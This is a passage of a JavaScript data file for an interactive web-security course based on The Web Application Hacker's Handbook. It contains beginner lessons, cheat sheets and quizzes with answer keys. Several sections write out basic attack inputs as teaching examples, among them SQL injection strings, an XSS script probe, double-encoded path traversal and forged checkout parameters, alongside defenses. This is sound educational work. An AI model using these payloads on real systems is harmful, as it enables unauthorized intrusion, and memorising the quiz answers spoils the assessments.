// The Web Application Hacker's Handbook (2nd Edition) - Upgraded Full Curriculum
// Authentic technical content, Basic->Intermediate->Advanced tracks, cheat sheets, interview Q&A, and 80+ quizzes

(typeof window !== 'undefined' ? window : global).WAHH_CURRICULUM = [
  {
    "id": "start-here",
    "number": -1,
    "title": "Start Here: Zero-to-Hero Beginner Guide",
    "subtitle": "HTML, JS, SQL, HTTP, Terminal & Simple Glossary (For Absolute Beginners)",
    "icon": "rocket",
    "category": "Orientation",
    "level": "Basic",
    "readingTime": "25 min",
    "overview": "Starting from zero? No problem! This beginner crash course explains how the web works, HTML/JS/SQL basics, terminal and curl commands, and a simple plain-English glossary \u2014 so you can easily understand every chapter from Chapter 1 onward.",
    "topics": [
      {
        "title": "Absolute Beginner Foundations",
        "subtopics": [
          "How the Web Works (Restaurant Analogy)",
          "HTML & DOM Basics (Why XSS Works)",
          "JavaScript & DevTools Console",
          "SQL Basics (Why SQL Injection Works)",
          "Linux Terminal & cURL Essentials",
          "Simple Security Glossary (Easy English)"
        ]
      }
    ],
    "cheatSheet": [
      {
        "title": "Inspect Network",
        "probe": "Press F12 in Browser",
        "payload": "Open Network tab -> click any request",
        "defense": "Always check Headers, Payload, and Response."
      },
      {
        "title": "Basic cURL GET",
        "probe": "Terminal HTTP test",
        "payload": "curl -v http://127.0.0.1:8080/api/health",
        "defense": "Shows raw HTTP status, headers, and JSON body."
      },
      {
        "title": "Basic cURL POST",
        "probe": "Send JSON body",
        "payload": "curl -X POST -H \"Content-Type: application/json\" -d '{\"id\":2}' http://127.0.0.1:8080/api/lab/idor",
        "defense": "Core way to test APIs without a browser."
      },
      {
        "title": "Basic SQL",
        "probe": "Read rows from table",
        "payload": "SELECT username, role FROM users WHERE id = 1;",
        "defense": "Learn SELECT/WHERE/AND/OR/UNION before SQLi."
      }
    ],
    "sections": [
      {
        "id": "start-web-analogy",
        "title": "How the Web Works (Simple Restaurant Analogy)",
        "content": "\n### Imagine a Restaurant:\n* **You (Browser / Client)**: Customer who orders food.\n* **Waiter (HTTP Request / Response)**: Carries your order to the kitchen and brings back food.\n* **Kitchen (Web Server / Backend)**: Prepares your data using code (Python, PHP, Node.js).\n* **Storage Room (Database / SQL)**: Keeps users, passwords, products, and orders.\n\n```\n[ Browser (You) ]  --- HTTP Request (\"GET /profile?id=2\") --->  [ Server (Kitchen) ]\n                   <-- HTTP Response (200 OK, Alice's data) --         |\n                                                               [ Database (SQL) ]\n```\n\n**The Core Idea of Web Hacking:**\nYou control the waiter (the HTTP request)! If you change `id=2` to `id=1` on the order slip (IDOR), or write extra instructions that confuse the chef (SQL Injection), and the kitchen does not check it \u2014 a **security bug** happens!\n\n### First Step: HTTP Status Codes (Must Memorize)\n| Code | Simple Meaning |\n|:---|:---|\n| `200 OK` | Request succeeded, server returned data. |\n| `301 / 302` | Redirect \u2014 go to another URL. |\n| `400 Bad Request` | Your input format was wrong. |\n| `401 Unauthorized` | Server does not know WHO you are (please log in). |\n| `403 Forbidden` | Server knows who you are, but says NO (not allowed!). |\n| `404 Not Found` | That page or file does not exist. |\n| `500 Server Error` | Backend crashed (often reveals bugs or database errors!). |\n",
        "keyTakeaways": [
          "HTTP is just plain text messages between your browser and a server \u2014 anyone can edit them.",
          "Never confuse `401` (not logged in) with `403` (logged in, not permitted)."
        ]
      },
      {
        "id": "start-html-js",
        "title": "HTML, DOM & JavaScript in 5 Minutes (Why XSS Happens)",
        "content": "\n### What is HTML?\nHTML builds the structure of a web page using **tags**:\n```html\n<h1>Welcome, Alice!</h1>\n<input type=\"text\" name=\"search\" value=\"laptop\">\n<a href=\"https://example.com\">Click Here</a>\n```\n\n### What is JavaScript (JS)?\nJavaScript makes the page **interactive** \u2014 it runs **inside the user's browser**:\n```html\n<script>\n  alert(\"Hello from JavaScript!\");\n</script>\n```\n\n### Why Does XSS Happen?\nSuppose a website greets you with `<h1>Welcome, [YOUR NAME]</h1>`.\nIf you type `Alice`, the browser sees:\n`<h1>Welcome, Alice</h1>` (safe text).\n\nIf the website pastes your input **without escaping `<` and `>`**, and you type `<script>alert(1)</script>`, the browser cannot tell what is the site's HTML and what is your input \u2014 so it **runs your JavaScript**! That's **Cross-Site Scripting (XSS)**.\n\n### Try It Right Now (Safe!)\n1. Press `F12` in your browser \u2192 open the **Console** tab.\n2. Type `document.title` and hit Enter \u2192 you just read the page's DOM!\n3. Type `2 + 2` \u2192 JavaScript runs right in your browser.\n",
        "keyTakeaways": [
          "XSS happens whenever user input is treated as HTML/JavaScript code instead of plain text.",
          "Press `F12` (DevTools) often \u2014 Network & Console tabs are your #1 free hacking tools."
        ]
      },
      {
        "id": "start-sql-basics",
        "title": "SQL Basics in 5 Minutes (Why SQL Injection Happens)",
        "content": "\n### What is a Database Table?\nThink of an Excel sheet named **`users`**:\n| id | username | password | role |\n|:---|:---|:---|:---|\n| 1 | admin | secret123 | admin |\n| 2 | alice | alice2026 | user |\n\n### 4 SQL Queries You Must Know\n```sql\n-- 1. Read all columns for a user\nSELECT * FROM users WHERE username = 'alice';\n\n-- 2. Check BOTH conditions (AND)\nSELECT * FROM users WHERE username = 'alice' AND password = 'alice2026';\n\n-- 3. Combine two SELECT queries (UNION \u2014 same number of columns!)\nSELECT title, price FROM products\nUNION\nSELECT username, role FROM users;\n\n-- 4. Comments in SQLite / MySQL ignore the rest of the line\nSELECT * FROM users WHERE username = 'admin' -- ' AND password = 'wrong';\n```\n\n### Why Does SQL Injection (SQLi) Happen?\nIf a developer builds a query by **gluing strings together** (`\"... WHERE username = '\" + userInput + \"'\"`), an attacker's single quote `'` closes the text early and `--` comments out the password check!\n**Fix**: Always use **Parameterized Queries** (`WHERE username = ?`) so the database never runs user text as SQL commands.\n",
        "keyTakeaways": [
          "Single quote `'` breaks out of SQL text strings; `--` comments out the rest of the line.",
          "Practice this immediately inside **Live Labs \u2192 Lab 1: SQL Injection**!"
        ]
      },
      {
        "id": "start-terminal-curl",
        "title": "Terminal, cURL & Your First Lab Practice Loop",
        "content": "\n### 6 Basic Terminal Commands (Windows PowerShell / Linux)\n| Command | What It Does |\n|:---|:---|\n| `ls` (or `dir`) | List files in the current folder |\n| `cd folder` | Move into a folder |\n| `cat file.txt` | Print text inside a file |\n| `pwd` | Show which folder you are currently inside |\n| `python server.py` | Start this academy's local lab server |\n| `curl -s http://...` | Send a raw HTTP request & print the response |\n\n### Your Beginner Practice Checklist (Start Easy!)\n1. Start the server: `python server.py` and open `http://127.0.0.1:8080`.\n2. Go to **Live Labs** tab \u2192 solve **Lab 1 (SQLi)** on Easy \u2192 copy the `FLAG{...}` string.\n3. Paste it into the **CTF Flag Submission** box at the top of Live Labs to earn your first **+100 pts**!\n4. Next, try **Lab 4 (IDOR)**, **Lab 3 (Path Traversal)**, **Lab 2 (XSS)**, and then the harder labs (`Auth`, `Logic`, `SSRF`, `Mass Assignment`).\n5. Use **Hint 1 \u2192 Hint 2** before clicking **Solution** \u2014 struggling for 2 minutes builds real memory!\n",
        "keyTakeaways": [
          "Don't just read \u2014 run every lab on Easy \u2192 Medium \u2192 Hard \u2192 Patched to see both the attack and the fix.",
          "Use the CTF Flag Scoreboard in Live Labs to track your real hands-on progress (0/8 \u2192 8/8)."
        ]
      },
      {
        "id": "start-glossary",
        "title": "Friendly Beginner Glossary (Simple English)",
        "content": "\n| Term | Easy Explanation |\n|:---|:---|\n| **Vulnerability** | A mistake (flaw) in code or settings that lets someone misuse a website. |\n| **Exploit / Payload** | The input or trick used to trigger a bug (for example, `' OR 1=1--`). |\n| **Authentication (AuthN)** | Checking **WHO** you are (logging in with a username, password, or MFA). |\n| **Authorization (AuthZ)** | Checking **WHAT** you are allowed to do (admin vs. normal user). |\n| **Cookie / Session** | A small token saved in your browser that remembers you are logged in. |\n| **Parameter** | A value sent inside a request (for example, in `?id=2`, `id` is the parameter). |\n| **Sanitization / Encoding** | Turning risky characters (`<`, `>`, `'`) into safe plain text. |\n| **Canonicalization** | Converting an encoded path or text (like `%2e%2e%2f`) into its real final form (`../`). |\n| **Proxy (Burp Suite)** | A tool between your browser and the server that lets you pause and edit requests. |\n| **CVSS Score** | A rating of how serious a bug is (`0.0` low to `9.0\u201310.0` critical). |\n| **CVE** | The official ID number for a known public security bug (for example, `CVE-2024-4577`). |\n| **Remediation / Patch** | The official update or safe code fix that closes a bug. |\n",
        "keyTakeaways": [
          "Whenever you hit an unfamiliar word in later chapters, press `Ctrl + K` to search it here.",
          "Once you finish this module, move straight to **Ch 1 \u2192 Ch 2 \u2192 Ch 3** using the Basic filter!"
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-start-1",
        "question": "In the Restaurant analogy, which HTTP status code means 'I know who you are (logged in), but you are NOT allowed to enter the admin kitchen'?",
        "options": [
          "`200 OK`",
          "`401 Unauthorized`",
          "`403 Forbidden`",
          "`404 Not Found`"
        ],
        "correctIndex": 2,
        "explanation": "`401` means unauthenticated (missing/invalid login). `403 Forbidden` means authenticated, but lacking permission (authorization failure).",
        "difficulty": "Easy"
      },
      {
        "id": "q-start-2",
        "question": "Which SQL symbol ignores the rest of the query line in SQLite/MySQL (commonly used to skip password checks in SQLi)?",
        "options": [
          "`//`",
          "`--`",
          "`<>`",
          "`&&`"
        ],
        "correctIndex": 1,
        "explanation": "`--` starts a single-line SQL comment, causing the database to ignore trailing conditions like `AND password = '...'`.",
        "difficulty": "Easy"
      },
      {
        "id": "q-start-3",
        "question": "Why does Cross-Site Scripting (XSS) happen when a website reflects user input directly into HTML?",
        "options": [
          "Because HTTPS is turned off",
          "Because the browser cannot distinguish the website's own HTML/JS tags from unescaped user input",
          "Because SQL databases execute HTML",
          "Because cookies are too long"
        ],
        "correctIndex": 1,
        "explanation": "If `<`, `>`, and quotes are not encoded, the browser parses injected markup/scripts as real code inside the page.",
        "difficulty": "Easy"
      },
      {
        "id": "q-start-4",
        "question": "What is the main difference between Authentication and Authorization?",
        "options": [
          "Authentication checks WHO you are; Authorization checks WHAT you are allowed to do",
          "Authentication runs in CSS; Authorization runs in HTML",
          "They mean the exact same thing",
          "Authorization only checks password length"
        ],
        "correctIndex": 0,
        "explanation": "Authentication proves identity (login). Authorization verifies permissions on every requested resource and action.",
        "difficulty": "Easy"
      }
    ],
    "labLink": {
      "lab": "sqli",
      "label": "Start Lab 1: SQLi"
    }
  },
  {
    "id": "intro",
    "number": 0,
    "title": "Course Introduction & Overview",
    "subtitle": "Course Overview, Prerequisites & Roadmap",
    "icon": "compass",
    "category": "Orientation",
    "readingTime": "15 min",
    "overview": "Set up your mindset and methodology for web penetration testing based on The Web Application Hacker's Handbook (2nd Edition). Learn the evolution of web security and navigate the 21 handbook modules.",
    "sections": [
      {
        "id": "intro-overview",
        "title": "Course Overview & Prerequisites",
        "content": "\n### Welcome to The Web Application Hacker's Handbook Interactive Platform\n\nThe Web Application Hacker's Handbook (WAHH) is the definitive bible of web application security testing. This interactive platform breaks down the entire 21-chapter methodology into structured modules, complete with technical deep-dives, cheat sheets, attack vectors, defensive controls, and interactive self-assessment quizzes for every single chapter.\n\n#### Target Audience & Skill Level\n* **Penetration Testers & Security Researchers**: Elevate your black-box and white-box web assessment skills to professional audit standards.\n* **Web Developers & Software Engineers**: Understand how adversaries think, tamper with requests, and bypass superficial controls.\n* **AppSec & DevSecOps Specialists**: Build robust defenses, implement architectural boundaries, and automate security checks.\n\n#### Key Prerequisites\n1. **HTTP/HTTPS Fundamentals**: Understanding stateless request/response pairs, verbs (GET, POST, PUT, DELETE, OPTIONS), status codes, and headers.\n2. **Client-Side Technologies**: HTML5, DOM manipulation, JavaScript runtime, cookies, localStorage, and Same-Origin Policy (SOP).\n3. **Server-Side & Databases**: Relational databases (SQL), NoSQL, backend frameworks (Node, PHP, Java, ASP.NET, Python), and API architectures.\n4. **Tooling Mindset**: Working knowledge of an intercepting proxy (Burp Suite, OWASP ZAP) and browser developer tools.\n",
        "keyTakeaways": [
          "Web apps present a unique threat model because the client is completely under the attacker's control.",
          "Testing requires methodical mapping before jumping into automated fuzzing or exploitation.",
          "Hands-on practice alongside structured theory is crucial to mastering input manipulation."
        ]
      },
      {
        "id": "intro-zero-to-hero",
        "title": "Zero-to-Hero Prerequisites & 3-Stage Learning Path",
        "content": "\n### Before You Hack: 4 Core Foundations (Absolute Basics)\nIf you are starting from zero, master these four building blocks first \u2014 every chapter in this academy builds directly on them:\n\n1. **HTTP Request / Response Anatomy**:\n```http\nPOST /api/lab/sqli HTTP/1.1\nHost: 127.0.0.1:8080\nContent-Type: application/json\nCookie: session=demo_user_1\n\n{\"scenario\":\"login\",\"input\":\"admin' --\",\"difficulty\":\"easy\"}\n```\n   * **Line 1**: Method (`GET`, `POST`, `PUT`, `DELETE`), Path (`/api/...`), Protocol (`HTTP/1.1`).\n   * **Headers**: Metadata (`Host`, `Cookie`, `Authorization`, `Origin`, `Content-Type`).\n   * **Body**: Data payload (form-encoded, JSON, XML, multipart upload).\n   * **Status Codes**: `200 OK`, `302 Redirect`, `400 Bad Request`, `401 Unauthorized` (who are you?), `403 Forbidden` (not allowed), `500 Server Error` (often leaks stack traces/SQL errors).\n\n2. **Cookies vs Sessions vs JWT**:\n   * **Session Cookie**: Server stores user state in DB/Redis; browser sends an opaque random token (`session=abc...`).\n   * **JWT (JSON Web Token)**: `header.payload.signature` \u2014 Base64URL-encoded JSON. Anyone can **decode** it (use the **Decoder** tab!), only the server with the secret key can **verify/sign** it.\n\n3. **Browser DevTools (`F12`) & `curl`**:\n   * Open **Network** tab to inspect every API call, request header, cookie, and JSON response.\n   * Right-click any request \u2192 **Copy as cURL** to replay and tamper parameters from your terminal.\n\n4. **Burp Suite Community Setup (Optional Pro Workflow)**:\n   * Run this academy locally via `python server.py` (`http://127.0.0.1:8080`).\n   * Configure Burp Proxy listener (e.g., `127.0.0.1:8081` to avoid conflicting with port `8080`), send requests to **Repeater**, and test payloads against the **Live Local Labs** in the Security Playground tab.\n\n### Your 3-Stage Learning Path (Basic \u2192 Intermediate \u2192 Advanced)\n| Stage | Modules | What You Master |\n|:---|:---|:---|\n| **Stage 1: Basic** | Intro, Ch 1\u20135, Ch 15 | Core problem, HTTP, encodings, recon, client-side bypass, info leaks |\n| **Stage 2: Intermediate** | Ch 6\u201313, Ch 20 | Auth/MFA, sessions/JWT, IDOR, SQLi, Path Traversal, CMDi, XXE, SSRF, Logic, XSS, CSRF, CORS |\n| **Stage 3: Advanced** | Ch 14, Ch 16\u201319, Ch 21 | Burp automation, native memory flaws, cloud/proxy architecture, app servers, source review, 13-phase methodology |\n",
        "keyTakeaways": [
          "Every web vulnerability starts with understanding raw HTTP requests, responses, headers, and state.",
          "Follow the sidebar level filters: Basic \u2192 Intermediate \u2192 Advanced, practicing each lab as you go.",
          "Use `python server.py` to unlock real SQLite-backed and sandboxed backend labs (SQLi, IDOR, Path Traversal, XSS)."
        ]
      },
      {
        "id": "intro-evolution",
        "title": "The Evolution of Web Application (In)security",
        "content": "\n### The Changing Landscape of Web Security\n\nIn the early days of the Internet, websites were static collections of hyperlinked HTML documents. Security was primarily network-perimeter focused: firewalls, packet filters, and bastion hosts.\n\n```\nTraditional Perimeter Model:\n[ Internet ] ---> [ Network Firewall ] ---> [ Hardened Web Server (Static Port 80) ]\n                  (Blocks ports 21, 22, etc.)\n\nModern Web Application Model:\n[ Internet ] ---> [ Firewall (Port 443 Open) ] ---> [ Complex App Tier ] ---> [ Internal Microservices ]\n                                                     - Custom Auth             - Databases (SQL/NoSQL)\n                                                     - Business Logic          - Message Queues / Cloud APIs\n                                                     - Payment Gateways        - Legacy Enterprise Systems\n```\n\n#### Why Web Applications Shifted the Attack Surface\n1. **The Tunneling Effect**: Firewalls must permit inbound HTTP/HTTPS (ports 80 & 443) for the business to operate. Any flaw in the application layer bypasses perimeter firewall rules entirely.\n2. **Bespoke Codebases**: Unlike standardized network services (e.g., OpenSSH, BIND) maintained by dedicated security engineers, web apps are frequently custom-built by developers facing tight delivery deadlines.\n3. **Proliferation of Connected Services**: Modern apps integrate third-party payment gateways, CRM APIs, single sign-on (SSO), cloud microservices, and internal databases, expanding the attack radius.\n",
        "keyTakeaways": [
          "The perimeter is no longer the network layer; the web application itself is the new perimeter.",
          "Every user-facing HTTP endpoint is an interface directly to backend business logic and databases."
        ]
      },
      {
        "id": "intro-approach",
        "title": "How to Approach Hands-On Web Penetration Testing",
        "content": "\n### The Hacker's Mindset: Systematic Decomposition\n\nA successful web penetration test is never random clicking. It follows a disciplined 4-stage loop:\n\n1. **Reconnaissance & Surface Mapping**: Document all endpoints, parameters, technologies, headers, and authentication states.\n2. **Analysis & Threat Modeling**: Determine where user data is parsed, how state is maintained, and which assumptions developers made.\n3. **Hypothesis & Targeted Probing**: Devise specific edge-case tests (e.g., negative numbers, Unicode normalization, delimiter injection, state transitions).\n4. **Exploitation & Impact Demonstration**: Chain vulnerabilities to demonstrate real business impact (e.g., IDOR to privilege escalation to data exfiltration).\n",
        "keyTakeaways": [
          "Always map before you attack; unmapped parameters often harbor the most severe bugs.",
          "Question every developer assumption: 'Will the client ever send negative prices? Will tokens ever be reused?'"
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-intro-1",
        "question": "Why did the rise of web applications invalidate traditional network perimeter security (like firewalls)?",
        "options": [
          "Firewalls cannot inspect encrypted SSL/TLS traffic without a certificate.",
          "Web applications require ports 80 and 443 to remain open to the public, allowing attacks to bypass network packet filters directly into bespoke code.",
          "Network firewalls cannot handle high throughput connections.",
          "Web applications do not use standard IP addresses."
        ],
        "correctIndex": 1,
        "explanation": "Because web applications require public access to ports 80 (HTTP) and 443 (HTTPS), network firewalls must permit this traffic. Attacks against custom application logic, SQL injection, and authorization flaws ride straight through open web ports.",
        "difficulty": "Easy"
      },
      {
        "id": "q-intro-2",
        "question": "Which phase of web penetration testing must always precede aggressive automated fuzzing and exploitation?",
        "options": [
          "Final executive report writing",
          "Exploitation of remote code execution",
          "Reconnaissance, content discovery, and attack surface mapping",
          "Automated denial of service testing"
        ],
        "correctIndex": 2,
        "explanation": "Thorough reconnaissance and mapping of endpoints, parameters, and technologies ensure you understand the application's attack surface before probing specific injection points or logic flaws.",
        "difficulty": "Easy"
      },
      {
        "id": "q-intro-3",
        "question": "What is the primary security flaw inherent in trusting client-side logic (e.g., JavaScript validation)?",
        "options": [
          "JavaScript executes slower than compiled C code.",
          "The client runtime is completely controlled by the user, who can modify DOM elements, bypass JS validation, or forge raw HTTP requests.",
          "Web browsers do not support encryption.",
          "JavaScript lacks regular expression support."
        ],
        "correctIndex": 1,
        "explanation": "Any client-side restriction can be trivialized by intercepting the HTTP request using a proxy or sending custom requests via curl or scripts.",
        "difficulty": "Easy"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Course Overview & Prerequisites",
        "subtopics": [
          "The Evolution of Web Application (In)security",
          "Target Audience, Skill Level, and Prerequisites",
          "How to Approach Hands-On Web Penetration Testing",
          "Structure and Navigation of the 21 Handbook Modules"
        ]
      }
    ]
  },
  {
    "id": "ch1",
    "number": 1,
    "title": "Chapter 1: Web Application (In)security",
    "subtitle": "The Core Security Problem: Users Can Submit Arbitrary Input",
    "icon": "shield-alert",
    "category": "Fundamentals",
    "readingTime": "20 min",
    "overview": "Discover the fundamental root cause of almost all web vulnerabilities: users can submit arbitrary input. Understand the collapse of perimeter defense and why modern web security relies on application-level controls.",
    "sections": [
      {
        "id": "ch1-evolution",
        "title": "The Evolution & Functions of Web Applications",
        "content": "\n### From Static Documents to Dynamic Web Applications\n\nWeb applications have evolved from simple brochure websites into complex distributed software running critical societal infrastructure:\n* **E-Commerce & Financial Transactions**: Real-time payment processing, banking ledgers, and credit applications.\n* **Corporate Portals & SaaS**: CRM, ERP, HR systems handling proprietary intellectual property and confidential personnel records.\n* **Critical Infrastructure & Healthcare**: Medical records (HIPAA/GDPR), IoT control panels, and cloud resource management.\n\n#### Benefits & Business Drivers\n* **Ubiquitous Client**: Zero client-side installation\u2014anyone with a browser on any OS can access the service.\n* **Instant Deployment**: Updates are deployed centrally to the server without distributing patches to thousands of end-users.\n* **Cross-Platform Compatibility**: Standardization on web protocols ensures broad reach across mobile, desktop, and embedded devices.\n",
        "keyTakeaways": [
          "The immense business value of web apps has concentrated valuable data and functionality on the web tier.",
          "Centralization means a single web flaw can compromise all users simultaneously."
        ]
      },
      {
        "id": "ch1-core-problem",
        "title": "The Core Security Problem: Arbitrary Input",
        "content": "\n### The Fundamental Axiom of Web Security\n\n> **\"All user input is untrusted and can be arbitrarily manipulated.\"**\n\nA web application cannot constrain the client environment. While developers write HTML forms with `maxlength=\"10\"` or `<select>` dropdowns with pre-set options, the client can use an intercepting proxy to forge **any arbitrary byte stream** in any header, cookie, query string, or request body.\n\n```http\nPOST /checkout HTTP/1.1\nHost: shop.example.com\nContent-Type: application/x-www-form-urlencoded\n\nitem_id=9812&quantity=1&price_override=-50.00&discount_code=ADMIN%27+OR+%271%27=%271\n```\n\n#### Key Problem Factors\n1. **Underdeveloped Security Mindset**: Developers are trained to implement functional features under strict deadlines rather than defensive boundaries.\n2. **Framework Deceptions**: Modern high-level frameworks abstract away raw HTTP, leading developers to assume request values are already sanitized or trustworthy.\n3. **Complex Multi-Tier Architecture**: Input passes through reverse proxies, web application firewalls (WAFs), API gateways, application runtimes, database drivers, and template engines\u2014each parsing data differently.\n4. **Rapidly Evolving Technologies**: Single Page Applications (SPAs), GraphQL, WebSockets, and microservices introduce new attack surfaces faster than security controls mature.\n",
        "keyTakeaways": [
          "Never rely on client-side constraints for security enforcement.",
          "The core vulnerability is treating user-supplied data as instructions rather than inert data."
        ]
      },
      {
        "id": "ch1-perimeter",
        "title": "The New Security Perimeter & The Future",
        "content": "\n### The Demise of 'This Site Is Secure'\n\nThe padlock icon in the browser address bar only indicates **channel encryption (HTTPS/TLS)**\u2014it proves that communication between the browser and server is encrypted against eavesdroppers on the local Wi-Fi. It says **nothing** about the security of the application code itself!\n\n```\n[ TLS / SSL Encryption Layer ] = Secures Data In Transit (Prevents MITM)\n         |\n         v\n[ Web Application Logic ]     = Vulnerable to SQLi, IDOR, Logic Flaws, Auth Bypass\n```\n\nAn attacker can easily send an SQL injection payload inside a valid, TLS-encrypted HTTPS POST request. HTTPS faithfully encrypts the malicious attack string and delivers it securely to the vulnerable database parser!\n\n#### The Future of Web Security\n* Shifting security left: Static Application Security Testing (SAST), Dynamic Testing (DAST), and Software Composition Analysis (SCA).\n* Zero Trust Architectures: Explicit verification at every boundary; mutual TLS (mTLS) between internal microservices.\n* Robust content boundaries: Content Security Policy (CSP), subresource integrity, and type-safe parameterized query APIs.\n",
        "keyTakeaways": [
          "HTTPS secures data in transit; it does not protect the application from malicious input.",
          "Security must be built into application logic, session management, and data access layers."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch1-1",
        "question": "What is the single core security problem underlying almost all web application vulnerabilities?",
        "options": [
          "Web servers use open-source operating systems like Linux.",
          "Users can submit arbitrary input and bypass any client-side constraints.",
          "HTTP is an unencrypted protocol by default.",
          "Web applications lack SSL/TLS digital certificates."
        ],
        "correctIndex": 1,
        "explanation": "Because the client machine and network connection are entirely under user control, users can submit any arbitrary input directly to the server, bypassing all client-side UI restrictions.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch1-2",
        "question": "A website displays an HTTPS lock icon in the browser address bar. What does this guarantee?",
        "options": [
          "The website cannot be compromised by SQL Injection or Cross-Site Scripting.",
          "The backend database is encrypted and secure.",
          "Network traffic between the user's browser and the server is encrypted against eavesdropping and tampering in transit.",
          "The web application has passed an independent security penetration test."
        ],
        "correctIndex": 2,
        "explanation": "HTTPS only ensures transport-layer confidentiality and integrity between browser and server. Malicious payloads (like SQL injection or XSS) travel through HTTPS without restriction.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch1-3",
        "question": "If an HTML form uses `<input type='number' min='1' max='5' name='qty'>`, how can an attacker submit `qty=-99`?",
        "options": [
          "By executing a buffer overflow against the browser kernel.",
          "By intercepting the outgoing HTTP request using a web proxy (like Burp Suite) and editing the parameter value before forwarding.",
          "It is impossible because modern browsers forbid modifying HTML attributes.",
          "By cracking the web server's TLS private key."
        ],
        "correctIndex": 1,
        "explanation": "Web proxies intercept outgoing HTTP traffic between the browser and server, allowing the penetration tester to freely change parameters, headers, and request bodies regardless of HTML validation.",
        "difficulty": "Medium"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "The Evolution of Web Applications",
        "subtopics": [
          "Common Web Application Functions",
          "Benefits of Web Applications"
        ]
      },
      {
        "title": "Web Application Security",
        "subtopics": [
          "\"This Site Is Secure\"",
          "The Core Security Problem: Users Can Submit Arbitrary Input",
          "Key Problem Factors",
          "The New Security Perimeter",
          "The Future of Web Application Security"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary"
        ]
      }
    ]
  },
  {
    "id": "ch2",
    "number": 2,
    "title": "Chapter 2: Core Defense Mechanisms",
    "subtitle": "Handling User Access, Input Validation & Attack Mitigation",
    "icon": "lock",
    "category": "Fundamentals",
    "readingTime": "25 min",
    "overview": "Examine the fundamental defensive pillars required by every secure web application: handling user access (authn, authz, sessions), input handling (boundary validation, canonicalization), and handling attackers (audit logging, fail-secure error handling).",
    "sections": [
      {
        "id": "ch2-user-access",
        "title": "Handling User Access: The Trinity of Security",
        "content": "\n### The Access Control Triad\n\nManaging user access requires three interrelated but distinct mechanisms working in lockstep:\n\n```\n[ Unauthenticated Request ]\n          |\n          v\n1. Authentication (Who are you?)\n   - Passwords, MFA tokens, Biometrics, Certificates\n          |\n          v\n2. Session Management (How do we remember you across stateless HTTP?)\n   - Cryptographically random session tokens / JWTs\n          |\n          v\n3. Access Control / Authorization (What are you permitted to do?)\n   - Role-Based (RBAC), Attribute-Based (ABAC), Resource ownership checks\n```\n\n#### Common Failures in the Access Chain\n* **Authentication Flaws**: Weak password policies, vulnerable password resets, lack of brute-force throttling, verbose login errors that leak username existence.\n* **Session Management Flaws**: Predictable session tokens (e.g., sequential integers, timestamps), token exposure in URLs or logs, lack of session invalidation on logout.\n* **Access Control Flaws (IDOR)**: Verifying that a user is logged in, but failing to check whether user A is authorized to view or edit user B's account (`GET /invoice?id=1002`).\n",
        "keyTakeaways": [
          "Authentication verifies identity; Authorization verifies permissions.",
          "Stateless HTTP requires session tokens to bridge authentication to ongoing authorization."
        ]
      },
      {
        "id": "ch2-input-handling",
        "title": "Handling User Input: Validation & Canonicalization",
        "content": "\n### Input Validation Paradigms\n\nApplications receive input from numerous sources: URL query strings, POST bodies, headers (User-Agent, Referer, Cookie), and uploaded files.\n\n#### 1. Reject Known Bad (Blacklisting) - Flawed\n* Attempts to detect malicious characters (e.g., `'`, `<`, `script`, `../`).\n* **Why it fails**: Attackers find endless bypasses using alternative encodings, casing (`<sCrIpt>`), nested tags (`<scr<script>ipt>`), null bytes, or alternative SQL comment syntax (`--`, `/* */`, `#`).\n\n#### 2. Accept Known Good (Whitelisting) - Best Practice\n* Defines an explicit regular expression or character set of permitted characters (e.g., an age field must match `^[0-9]{1,3}$`).\n* Rejects or strictly filters anything that does not conform.\n\n#### 3. Boundary Validation (Context-Aware Sanitization)\n* Data should be validated and encoded **at the boundary** where it transitions from one interpreter to another (e.g., parameterizing SQL queries before DB execution; HTML-entity encoding before reflecting into the DOM).\n\n#### Canonicalization & Multistep Validation Pitfall\nCanonicalization is the process of converting data into a standard, canonical representation. If validation runs **before** canonicalization, attackers bypass filters:\n\n```\nAttacker input: %252e%252e%252f (Double URL-encoded ../)\nFilter checks: Does input contain \"../\"? -> No! (Contains \"%252e%252e%252f\")\nApplication decodes: %25 -> % -> \"%2e%2e%2f\"\nApplication decodes again: \"%2e%2e%2f\" -> \"../\" (Path Traversal Executed!)\n```\n",
        "keyTakeaways": [
          "Always prefer whitelisting over blacklisting.",
          "Always decode/canonicalize input FIRST before applying validation rules, or validate after all transforms are complete.",
          "Use parameterized interfaces (prepared statements) rather than ad-hoc input scrubbing."
        ]
      },
      {
        "id": "ch2-attackers",
        "title": "Handling Attackers: Logging, Errors & Resilience",
        "content": "\n### Managing the Adversary\n\nA mature application anticipates attacks and reacts defensibly:\n\n1. **Handling Errors Gracefully**:\n   * Never leak technical stack traces, database schema details, or library versions in HTTP responses.\n   * Return generic, user-friendly error pages while writing detailed diagnostic traces to internal server logs.\n2. **Audit Logging & Forensics**:\n   * Log critical security events: failed logins, password changes, privilege elevations, and access control denials.\n   * Protect log integrity: ensure logs cannot be tampered with or injected with fake CRLF newlines (Log Injection).\n3. **Alerting & Rate Limiting**:\n   * Detect automated scanning anomalies (e.g., 50 404s per minute from a single IP or session).\n   * Implement progressive delays, CAPTCHAs, or temporary IP/account lockouts to defeat brute-force automation.\n",
        "keyTakeaways": [
          "Verbose error messages provide reconnaissance intelligence to attackers.",
          "Logs must record who did what, when, and from what IP without logging sensitive credentials."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch2-1",
        "question": "What is the critical distinction between Authentication and Access Control (Authorization)?",
        "options": [
          "Authentication encrypts passwords, while Access Control hashes them.",
          "Authentication verifies who a user is; Access Control verifies what resources and actions that user is permitted to access.",
          "Authentication runs in the client browser, while Access Control runs on the web server.",
          "There is no distinction; they are two terms for the same mechanism."
        ],
        "correctIndex": 1,
        "explanation": "Authentication establishes identity (e.g., verifying username and password). Authorization enforces permissions (e.g., ensuring a regular user cannot access administrative APIs or other users' private records).",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch2-2",
        "question": "Why is 'blacklisting' (rejecting known bad input) considered inherently inferior to 'whitelisting' (accepting known good)?",
        "options": [
          "Blacklisting requires too much server CPU power.",
          "Attackers can frequently bypass blacklists using alternate encodings, obscure syntax variations, or null bytes that the filter author forgot to include.",
